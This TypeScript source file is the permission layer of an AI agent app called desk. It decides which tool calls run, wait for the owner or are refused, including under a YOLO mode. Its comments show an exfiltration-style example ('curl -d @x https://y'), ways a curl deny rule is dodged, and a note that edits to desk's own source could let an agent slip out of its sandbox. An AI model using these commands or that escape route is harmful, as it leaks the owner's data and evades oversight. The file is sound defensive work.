// Which tool calls run, which wait for the owner, and which are refused.
// Rules apply in order and the last match wins: desk's own rows, then the
// owner's file, then the thread's "always" answers. A chat the owner put in
// YOLO gets YOLO's rows between the owner's and the thread's, and nothing
// here turns YOLO on (docs/spec/yolo.md). Rules change only through
// the owner: by editing the file (a path no command or tool may write), or by
// answering an ask in the UI. No tool can add or change a rule.
import { existsSync, lstatSync, readFileSync } from "node:fs";
import { homedir } from "node:os";
import { basename, dirname, join, relative, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { z } from "zod";
import { config } from "../config.ts";
import { expandHome, isInside, OutsideWorkspaceError, realish } from "../tools/paths.ts";
import type { EventData, PermissionEffect, PermissionRule, PermMode, StoredEvent } from "../types.ts";
import { nameOf, programsOf } from "./programs.ts";
import { type Flag, readCommand, riskOf } from "./risk.ts";

export const BUILTIN_RULES: PermissionRule[] = [
  { tool: "*", effect: "ask" },
  { tool: "read_file", effect: "allow" },
  { tool: "list_files", effect: "allow" },
  { tool: "search", effect: "allow" },
  // The sandbox policy keeps them inside the workspace and off protected files.
  { tool: "write_file", effect: "allow" },
  { tool: "edit_file", effect: "allow" },
  { tool: "run_command", effect: "allow" },
  { tool: "run_command", match: "network", effect: "ask" },
  // Chats talking to chats: crossing a workspace asks in the tools themselves.
  { tool: "list_chats", effect: "allow" },
  { tool: "read_message", effect: "allow" },
  { tool: "send_to_chat", effect: "allow" },
  { tool: "ask_chat", effect: "allow" },
  // Returns only text desk's packages registered: no files, commands or network (owner, 2026-12-18).
  { tool: "desk_help", effect: "allow" },
  // The tool asks the owner itself, every time, never "Always". Without this
  // row the `*` row would put a generic card, with "Always", in front of it.
  { tool: "change_workspace", effect: "allow" },
  // Chats under chats (docs/spec/child-chats.md, decision 4). The owner chose
  // no card for a child in this chat's folder or inside it: the limits are
  // the brake. A folder outside asks in start_chat itself, once, never
  // "Always", whatever the rules say. read_chat reads only this chat's own.
  { tool: "start_chat", effect: "allow" },
  { tool: "read_chat", effect: "allow" },
  // The agent's browser (docs/spec/browser.md, GR-B4): empty, sandboxed, and
  // closed to local addresses, so these run unasked. check() adds the chat's
  // network need to a web page, and browser_upload isn't here, so the `*`
  // row asks for it, under YOLO too: it sends the owner's files to a site.
  { tool: "browser_navigate", effect: "allow" },
  { tool: "browser_click", effect: "allow" },
  { tool: "browser_type", effect: "allow" },
  { tool: "browser_read", effect: "allow" },
  { tool: "browser_screenshot", effect: "allow" },
  { tool: "browser_console", effect: "allow" },
  { tool: "browser_network", effect: "allow" },
  { tool: "browser_tabs", effect: "allow" },
  { tool: "browser_close", effect: "allow" },
  // Writes inside the workspace, as write_file does, and checks its path.
  { tool: "browser_save_download", effect: "allow" },
];

// `resource` is what a rule's `match` is compared with (see resourceOf).
// `ignoreCase` is set for a path on a filesystem that ignores letter case.
export type PermissionCall = { tool: string; resource: string; ignoreCase?: boolean };

// A `*` matches any run of characters, slashes included. `\*` matches a
// star and `\\` a backslash, so a rule can name a resource exactly (see
// alwaysRule). Everything else is literal. A star is null in the list.
function globPieces(glob: string): (string | null)[] {
  const pieces: (string | null)[] = [];
  for (let i = 0; i < glob.length; i++) {
    const char = glob[i]!;
    const next = glob[i + 1];
    const isEscape = char === "\\" && (next === "*" || next === "\\");
    if (isEscape) {
      pieces.push(next);
      i++;
      continue;
    }
    pieces.push(char === "*" ? null : char);
  }
  return pieces;
}

// Letter case as a regex's "i" flag folds it, so no match result changed
// when the regex went away. Always one code unit out for one in, so a folded
// text keeps its positions.
function foldCase(char: string): string {
  const code = char.charCodeAt(0);
  if (code < 128) return code >= 97 && code <= 122 ? String.fromCharCode(code - 32) : char;
  const upper = char.toUpperCase();
  const changesLength = upper.length !== 1;
  const leavesAscii = upper.charCodeAt(0) < 128;
  return changesLength || leavesAscii ? char : upper;
}

function foldText(text: string): string {
  // Plain ASCII, nearly every command, folds in one native call.
  if (/^[\x00-\x7f]*$/.test(text)) return text.toUpperCase();
  const folded: string[] = new Array(text.length);
  for (let at = 0; at < text.length; at++) folded[at] = foldCase(text[at]!);
  return folded.join("");
}

// The literal text between the stars: "a*b*c" is ["a", "b", "c"].
function globRuns(glob: string): string[] {
  const runs = [""];
  for (const piece of globPieces(glob)) {
    if (piece === null) runs.push("");
    else runs[runs.length - 1] += piece;
  }
  return runs;
}

// The first run must open the text, the last must close it, and the runs
// between must appear in order, each at its first place after the one before.
// Taking each first is enough, since an earlier match only leaves more text
// for the runs after it. Built-in string search does the work, so a long
// command takes the time of a few searches, never a regex's backtracking.
function globMatches(glob: string, text: string, ignoreCase: boolean): boolean {
  const runs = globRuns(ignoreCase ? foldText(glob) : glob);
  const line = ignoreCase ? foldText(text) : text;
  if (runs.length === 1) return line === runs[0];
  const first = runs[0]!;
  const last = runs[runs.length - 1]!;
  const lastStart = line.length - last.length;
  if (lastStart < first.length) return false;
  if (!line.startsWith(first) || !line.endsWith(last)) return false;
  let from = first.length;
  for (const run of runs.slice(1, -1)) {
    const at = line.indexOf(run, from);
    if (at === -1 || at + run.length > lastStart) return false;
    from = at + run.length;
  }
  return true;
}

// With no matching rule a call waits for the owner.
export function decide(rules: PermissionRule[], call: PermissionCall): PermissionEffect {
  let effect: PermissionEffect = "ask";
  for (const rule of rules) {
    const toolMatches = rule.tool === "*" || rule.tool === call.tool;
    const resourceMatches = rule.match === undefined || globMatches(rule.match, call.resource, call.ignoreCase === true);
    if (toolMatches && resourceMatches) effect = rule.effect;
  }
  return effect;
}

// The command line for run_command; otherwise the workspace-relative real
// path the call names, so a symlink or another letter case can't reach a
// file under a name no rule matches. For start_chat that is the new chat's
// folder, read as start_chat reads it: "." for this chat's, "../other"
// outside it. For browser_navigate it is the page's origin, or the path of a
// file: page; for browser_upload, the files, one path to a line. The input
// is the model's, not yet parsed, so every field is checked before it is used.
export function resourceOf(tool: string, input: unknown, workspace: string): string {
  const fields = fieldsOf(input);
  if (tool === "run_command") return typeof fields.command === "string" ? fields.command : "";
  if (tool === "browser_navigate") return pageOf(fields.url, workspace);
  if (tool === "browser_upload") return uploadsOf(fields.paths, workspace);
  let path = typeof fields.path === "string" ? fields.path : ".";
  if (tool === "start_chat") path = typeof fields.folder === "string" ? expandHome(fields.folder) : ".";
  return workspacePath(path, workspace);
}

function workspacePath(path: string, workspace: string): string {
  const given = resolve(workspace, path);
  try {
    return relative(realish(workspace), realish(given)) || ".";
  } catch (err) {
    // A symlink loop: the tool refuses that path anyway.
    if (!(err instanceof OutsideWorkspaceError)) throw err;
    return relative(workspace, given) || ".";
  }
}

function parsedUrl(raw: unknown): URL | undefined {
  if (typeof raw !== "string") return undefined;
  try {
    return new URL(raw);
  } catch {
    return undefined;
  }
}

// "" for a page no rule can name: back, forward, an unreadable address. The
// tool refuses what it can't open.
function pageOf(raw: unknown, workspace: string): string {
  const url = parsedUrl(raw);
  if (url === undefined) return "";
  if (url.protocol === "http:" || url.protocol === "https:") return url.origin;
  if (url.protocol !== "file:") return "";
  try {
    return workspacePath(fileURLToPath(url), workspace);
  } catch (err) {
    // fileURLToPath refuses a file: URL that names another host.
    if (err instanceof TypeError) return "";
    throw err;
  }
}

// Sorted, so "Always" on a card allows these files in any order.
function uploadsOf(paths: unknown, workspace: string): string {
  const given = Array.isArray(paths) ? paths.filter((path): path is string => typeof path === "string") : [];
  return given.map((path) => workspacePath(path, workspace)).sort().join("\n");
}

// A browser opens a web page only through browser_navigate, and the page
// needs the network the chat's commands ask for.
function opensWebPage(tool: string, input: unknown): boolean {
  if (tool !== "browser_navigate") return false;
  const protocol = parsedUrl(fieldsOf(input).url)?.protocol;
  return protocol === "http:" || protocol === "https:";
}

// True when the workspace's filesystem ignores letter case, as macOS's does
// by default. There a folder the model creates as `SECRETS` is the owner's
// `secrets`, so path rules must match regardless of case. Found by asking for
// the workspace's own name with one letter's case flipped.
function ignoresCase(workspace: string): boolean {
  const name = basename(workspace);
  const at = name.search(/[a-z]/i);
  if (at === -1) return process.platform === "darwin";
  const letter = name[at]!;
  const flipped = letter === letter.toLowerCase() ? letter.toUpperCase() : letter.toLowerCase();
  return existsSync(join(dirname(workspace), name.slice(0, at) + flipped + name.slice(at + 1)));
}

function fieldsOf(input: unknown): Record<string, unknown> {
  return (typeof input === "object" && input !== null ? input : {}) as Record<string, unknown>;
}

// The six tools whose effects the sandbox keeps inside the workspace. YOLO
// allows only these. Adding a tool here widens YOLO: a guard-rail change.
const WORKSPACE_TOOLS = ["read_file", "list_files", "search", "write_file", "edit_file", "run_command"];

// A row of the owner's yolo.alwaysAsk: a call it matches still asks under YOLO.
export type AlwaysAskRow = { tool: string; match?: string };

// The mode a call is decided under, the owner's alwaysAsk rows, riskCheck,
// false only when the owner turned YOLO's risk check off, and what the step's
// checkpoint doesn't keep (unrecordedPaths), when it was listed. asks.ts works
// them out per call; a caller that gives none gets a chat that asks as usual.
export type Yolo = { mode: PermMode; alwaysAsk: AlwaysAskRow[]; riskCheck?: boolean; unrecorded?: string[] | "too many" };
const NO_YOLO: Yolo = { mode: "default", alwaysAsk: [] };

// What YOLO adds (docs/spec/yolo.md), nothing in default mode. The network
// row comes after the run_command row, because a rule with no `match` also
// matches the "network" resource: without it plain YOLO would hand every
// command the network. The owner's alwaysAsk rows come last, so they still ask.
function yoloRows(yolo: Yolo): PermissionRule[] {
  if (yolo.mode === "default") return [];
  const rows: PermissionRule[] = WORKSPACE_TOOLS.map((tool) => ({ tool, effect: "allow" }));
  const network = yolo.mode === "yolo_network" ? "allow" : "ask";
  rows.push({ tool: "run_command", match: "network", effect: network });
  for (const row of yolo.alwaysAsk) rows.push({ ...row, effect: "ask" });
  return rows;
}

// What a run_command rule is tried on (docs/security/audit.md, B-7): the
// line, each command in it, and each program in it as plainly named, in its
// own letter case and in lower case, so a deny on `curl*` also catches
// `make && curl …`, `/usr/bin/curl …`, `CURL …` (curl on macOS's filesystem),
// `sudo -u bob curl …` and `bash -c "curl …"`. Text desk can't read is also
// split plainly (plainCommands), since a shell runs the lines before one it
// can't parse. More parts can only add asks and denies.
//
// Each program in a command gets a copy of the words after it, so a line of
// 20,000 `sudo`s would build 20,000 near-full copies (B-11). Past
// MAX_PROGRAMS programs in one command only the first are expanded and
// `tooMuch` is set, so decideWithThread asks.
const MAX_PROGRAMS = 32;
type Parts = { parts: string[]; tooMuch: boolean };

function partsOf(command: string): Parts {
  const reading = readCommand(command);
  const parts = new Set([command]);
  let tooMuch = false;
  const addPlainly = (words: string[]) => {
    parts.add(words.join(" "));
    const programs = programsOf(words);
    if (programs.length > MAX_PROGRAMS) tooMuch = true;
    for (const at of programs.slice(0, MAX_PROGRAMS)) {
      const word = words[at]!;
      const rest = words.slice(at + 1);
      parts.add([word.slice(word.lastIndexOf("/") + 1), ...rest].join(" "));
      parts.add([nameOf(word), ...rest].join(" "));
    }
  };
  for (const segment of reading.segments) addPlainly(segment.words);
  for (const flag of reading.flags) {
    // A backslash before a newline joins two lines, unless it is quoted or in
    // a comment, which desk can't tell here, so both readings are tried.
    const joined = flag.segment.replace(/\\\n/g, "");
    for (const text of new Set([flag.segment, joined])) {
      for (const words of plainCommands(text)) addPlainly(words);
    }
  }
  return { parts: [...parts], tooMuch };
}

// Text desk can't read, split as plainly as can be: at every newline,
// operator and brace, with quotes and backslashes dropped.
function plainCommands(text: string): string[][] {
  // `2>&1`, `&>`, `>&` and `>|` are redirects, not the operators & and |.
  const plain = text.replace(/["'\\]/g, "").replace(/[<>]&|&>|>\|/g, ">");
  return plain.split(/[\n;&|(){}`]/).map(plainWords).filter((words) => words.length > 0);
}

// A piece's words without its redirects and their files: `2>/dev/null git
// clean`, `> log git clean` and `git>log clean` all run git.
function plainWords(piece: string): string[] {
  const words: string[] = [];
  const raw = piece.split(/\s+/);
  for (let at = 0; at < raw.length; at++) {
    const word = raw[at]!;
    const redirect = word.search(/[<>]/);
    if (redirect === -1) {
      if (word !== "") words.push(word);
      continue;
    }
    // Digits just before a redirect name a file descriptor: the 2 of `2>log`.
    const before = word.slice(0, redirect);
    if (!/^\d*$/.test(before)) words.push(before);
    // A redirect with nothing after it takes the next word as its file.
    if (/[<>]$/.test(word)) at++;
  }
  return words;
}

// The thread's rules come from the owner's "always" answers, so they can turn
// an ask into an allow, but a deny from desk's rows or the owner's file
// stands, whatever the mode. YOLO's rows come after the owner's, so they set
// aside the owner's ask rules on the workspace tools.
export function decideWithThread(owner: PermissionRule[], thread: PermissionRule[], call: PermissionCall, yolo: Yolo = NO_YOLO): PermissionEffect {
  const base = [...BUILTIN_RULES, ...owner];
  // run_command's "network" resource reads as the one part "network".
  const { parts, tooMuch } = call.tool === "run_command" ? partsOf(call.resource) : { parts: [call.resource], tooMuch: false };
  const effectsOn = (rules: PermissionRule[]) => parts.map((resource) => decide(rules, { ...call, resource }));
  if (effectsOn(base).includes("deny")) return "deny";
  // An "always" answer names the exact line it was given for, so it holds
  // even where one command of that line would ask on its own.
  if (decide(thread, call) === "allow") return "allow";
  // A line too long to take apart is one desk can't read, so it asks, even
  // under YOLO; a deny on any part it did build has already refused it.
  if (tooMuch) return "ask";
  return effectsOn([...base, ...yoloRows(yolo)]).includes("ask") ? "ask" : "allow";
}

// The rule an "allow always" answer adds to the thread: this tool on exactly
// this resource. The model wrote the resource, so its stars and backslashes
// are escaped: a `*` in it would otherwise widen the rule to other calls. For
// a network ask that is {run_command, "network", allow}.
export function alwaysRule(call: PermissionCall): PermissionRule {
  const exact = call.resource.replace(/[\\*]/g, "\\$&");
  return { tool: call.tool, match: exact, effect: "allow" };
}

// What happens to a call. `summary` is what the owner is shown when it asks,
// and `asks` the resources no rule allows, which an "always" answer allows.
// `reason` is set when a rule has its own reason to give the owner.
export type Verdict = { effect: PermissionEffect; summary: string; asks: string[]; reason?: string };

// A command that asks for network is checked as its command line and as
// "network", so turning network on can't get past a rule on the command: a
// deny on either refuses it, and it runs unasked only when both are allowed.
// A browser call that opens a web page is checked as its page and as the
// chat's command "network", so one switch, one deny and one "Always" cover both.
export function check(owner: PermissionRule[], thread: PermissionRule[], tool: string, input: unknown, workspace: string, yolo: Yolo = NO_YOLO): Verdict {
  const summary = resourceOf(tool, input, workspace);
  const isNetworkCommand = tool === "run_command" && fieldsOf(input).network === true;
  const ignoreCase = tool !== "run_command" && ignoresCase(workspace);
  const calls: PermissionCall[] = [{ tool, resource: summary, ignoreCase }];
  if (isNetworkCommand || opensWebPage(tool, input)) calls.push({ tool: "run_command", resource: "network" });
  const effects = calls.map((call) => decideWithThread(owner, thread, call, yolo));
  const asks = calls.filter((_, index) => effects[index] === "ask").map((call) => call.resource);
  if (effects.includes("deny")) return { effect: "deny", summary, asks };
  if (asks.length > 0) return { effect: "ask", summary, asks };
  const risk = riskReason(owner, thread, { tool, resource: summary, ignoreCase }, isNetworkCommand, yolo, workspace);
  // "Always for this thread" on the card then allows this exact line or path.
  if (risk !== undefined) return { effect: "ask", summary, asks: [summary], reason: `YOLO's risk check: ${risk}.` };
  return { effect: "allow", summary, asks };
}

// Text desk couldn't read may hold several commands, so no rule about one
// command speaks for it.
const READING_FLAGS = ["unreadable", "nested", "too-long"];

// write_file or edit_file over a file checkpoints don't keep. Creating a new
// one there loses nothing.
function overwriteFlags(path: string, workspace: string, unrecorded: Yolo["unrecorded"]): Flag[] {
  if (unrecorded === undefined || !existsSync(join(workspace, path))) return [];
  if (unrecorded === "too many") return [{ segment: path, rule: "L7", reason: "too many unrecorded files to check" }];
  const isUnrecorded = unrecorded.some((entry) => path === entry || path.startsWith(`${entry}/`));
  const reason = `overwrites \`${path}\`, which checkpoints don't keep, so rewind can't bring it back`;
  return isUnrecorded ? [{ segment: path, rule: "L7", reason }] : [];
}

// YOLO's risk check (docs/spec/yolo.md, "check gains the mode and the risk
// check"), on a call YOLO would otherwise run unasked: the reason of the first
// flag the owner hasn't already decided about, or undefined.
function riskReason(owner: PermissionRule[], thread: PermissionRule[], call: PermissionCall, network: boolean, yolo: Yolo, workspace: string): string | undefined {
  const isOn = yolo.mode !== "default" && yolo.riskCheck !== false;
  const isFileTool = call.tool === "write_file" || call.tool === "edit_file";
  const isChecked = isFileTool || call.tool === "run_command";
  if (!isOn || !isChecked) return undefined;
  // An "always" answer on a flagged card names this exact line or path.
  if (decide(thread, call) === "allow") return undefined;
  const files = yolo.unrecorded === undefined ? undefined : { workspace, home: homedir(), paths: yolo.unrecorded, ignoreCase: ignoresCase(workspace) };
  const flags = isFileTool ? overwriteFlags(call.resource, workspace, yolo.unrecorded) : riskOf(call.resource, network, files);
  // An owner's rule naming a command or path decides it, matched on its own:
  // `npm *` matches all of `npm test; curl -d @x https://y`, and a blanket
  // `{run_command, allow}` names nothing.
  const named = owner.filter((rule) => rule.match !== undefined);
  const ownerAllows = (flag: Flag) => {
    const isOneCommand = !READING_FLAGS.includes(flag.rule);
    return isOneCommand && decide(named, { ...call, resource: flag.segment }) === "allow";
  };
  return flags.find((flag) => !ownerAllows(flag))?.reason;
}

export function threadRules(events: StoredEvent[]): PermissionRule[] {
  const rules = events.filter((event) => event.type === "perm.rule");
  return rules.map((event) => (event.data as EventData["perm.rule"]).rule);
}

// "Work requested by another chat": "ask" runs it in peer mode; "own_rules"
// lets a chat act on a message from its own workspace under its own rules,
// as if the owner had asked.
export type PeerMode = "ask" | "own_rules";
const peerMode = z.enum(["ask", "own_rules"]);

// YOLO's switches, with desk's defaults where the owner's file says nothing
// (docs/spec/yolo.md, "The owner's settings").
export type YoloSetting = {
  available: boolean; // false: no YOLO anywhere, and chats that have it stop using it
  network: boolean; // false: no "YOLO + network"
  capTokens: number; // the cap a new YOLO session starts with
  offAfterClosedMinutes: number;
  minFreeGB: number; // YOLO turns off when a disk it writes to has less free
  riskCheck: boolean;
  alwaysAsk: AlwaysAskRow[];
  inDevCheckout: boolean; // true: YOLO may run in desk's own source in dev mode
};

// Frozen, so no code that imports them can loosen one for every chat.
export const YOLO_DEFAULTS: YoloSetting = Object.freeze({ available: true, network: true, capTokens: 2_000_000, offAfterClosedMinutes: 10, minFreeGB: 2, riskCheck: true, alwaysAsk: [], inDevCheckout: false });

// Strict, so a misspelt key is reported instead of silently dropping, say,
// an alwaysAsk row the owner believes is asking.
export const yoloSection = z.strictObject({
  available: z.boolean().optional(),
  network: z.boolean().optional(),
  capTokens: z.number().int().min(1).optional(),
  offAfterClosedMinutes: z.number().min(0).optional(),
  minFreeGB: z.number().min(0).optional(),
  riskCheck: z.boolean().optional(),
  alwaysAsk: z.array(z.strictObject({ tool: z.string().min(1), match: z.string().optional() })).optional(),
  inDevCheckout: z.boolean().optional(),
});

// The local ports the agent's browser may reach (docs/spec/browser.md, "The
// owner's local ports"): at most 10, none below 1024, never desk's own, which
// holds the owner's session. Strict, so a misspelt key is reported.
const browserPort = z.number().int().min(1024).max(65535).refine((port) => port !== config.port, "desk's own port");
const browserSection = z.strictObject({ localPorts: z.array(browserPort).max(10).optional() });

// `rules` is required: zod drops unknown keys, so a misspelt one would
// otherwise load as no rules and silently drop a deny.
const rulesFile = z.object({
  rules: z.array(
    z.object({
      tool: z.string().min(1),
      match: z.string().optional(),
      effect: z.enum(["allow", "ask", "deny"]),
    }),
  ),
  // The global setting, and each workspace's own, by real path.
  peers: z.object({ mode: peerMode.optional(), workspaces: z.record(z.string(), peerMode).optional() }).optional(),
  // Workspaces, by real path, whose .env files tools and commands may read.
  // Off unless the owner sets it here or in Settings (docs/principles.md 6).
  readEnvFiles: z.record(z.string(), z.boolean()).optional(),
  yolo: yoloSection.optional(),
  browser: browserSection.optional(),
});

// The owner's rules, `{"rules": [...]}`. A missing file means none. A broken
// one throws rather than being skipped, because skipping could drop a deny.
export function loadRules(file: string): PermissionRule[] {
  return readOwnerFile(file).rules;
}

// A workspace's own setting wins over the global one; "ask" by default.
export function loadPeerMode(file: string, workspace: string): PeerMode {
  const peers = readOwnerFile(file).peers;
  return peers?.workspaces?.[workspace] ?? peers?.mode ?? "ask";
}

// The setting as Settings shows it: the global mode and each workspace's own.
export function loadPeerSetting(file: string): { mode: PeerMode; workspaces: Record<string, PeerMode> } {
  const peers = readOwnerFile(file).peers;
  return { mode: peers?.mode ?? "ask", workspaces: peers?.workspaces ?? {} };
}

// Each workspace's readEnvFiles switch, as Settings shows it.
export function loadEnvFileSwitches(file: string): Record<string, boolean> {
  return readOwnerFile(file).readEnvFiles ?? {};
}

// A broken file hides .env files rather than stopping a reply: that is the
// safe side, and the owner sees the error in Settings.
export function envFilesReadable(file: string, workspace: string): boolean {
  try {
    return loadEnvFileSwitches(file)[workspace] === true;
  } catch {
    return false;
  }
}

// A broken yolo section throws, as broken rules do: the section sits in the
// one schema, so no call runs until the owner fixes the file.
export function loadYoloSetting(file: string): YoloSetting {
  return { ...YOLO_DEFAULTS, ...readOwnerFile(file).yolo };
}

// A broken file throws, as for YOLO: a port that isn't allowed is never opened.
export function loadBrowserPorts(file: string): number[] {
  return readOwnerFile(file).browser?.localPorts ?? [];
}

// Whether this folder is desk's own checkout, or holds it, while dev mode
// restarts desk on any edit under its src/.
export function inDevCheckout(workspace: string): boolean {
  if (!config.dev) return false;
  // The folder this code runs from, two levels up from src/permissions/.
  const checkout = realish(fileURLToPath(new URL("../..", import.meta.url)));
  const folder = realish(workspace);
  return isInside(checkout, folder) || isInside(folder, checkout);
}

// Why YOLO isn't used in this folder, if it isn't. In dev mode desk restarts
// with any edit under its own src/, unsandboxed, within moments, and an edit
// under src/web/ reloads into the owner's signed-in page. The owner watches a
// normal chat; under YOLO nobody does, so there it would be a quiet way out
// of the sandbox. The installed binary never runs a checkout, and M7's
// restart approval lifts this. Only the owner's yolo.inDevCheckout lifts it
// now, so a caller that doesn't pass it gets the refusal.
export function devCheckoutProblem(workspace: string, isAllowed = false): string | undefined {
  if (isAllowed) return undefined;
  return inDevCheckout(workspace) ? "YOLO isn't offered in desk's own source while dev mode restarts on edits" : undefined;
}

function readOwnerFile(file: string): z.infer<typeof rulesFile> {
  // existsSync follows a link, so a link to a file that is gone would read
  // as "no rules", dropping every deny. It fails closed instead.
  const isDanglingLink = lstatSync(file, { throwIfNoEntry: false })?.isSymbolicLink() === true && !existsSync(file);
  if (isDanglingLink) throw new Error(`${file} is a link to a file that is not there, so desk can't read your rules: restore the target or remove the link`);
  if (!existsSync(file)) return { rules: [] };
  let json: unknown;
  try {
    json = JSON.parse(readFileSync(file, "utf8"));
  } catch (err) {
    throw new Error(`${file} is not valid JSON: ${err instanceof Error ? err.message : String(err)}`);
  }
  const parsed = rulesFile.safeParse(json);
  if (!parsed.success) throw new Error(`${file} is not a valid rules file: ${z.prettifyError(parsed.error)}`);
  return parsed.data;
}
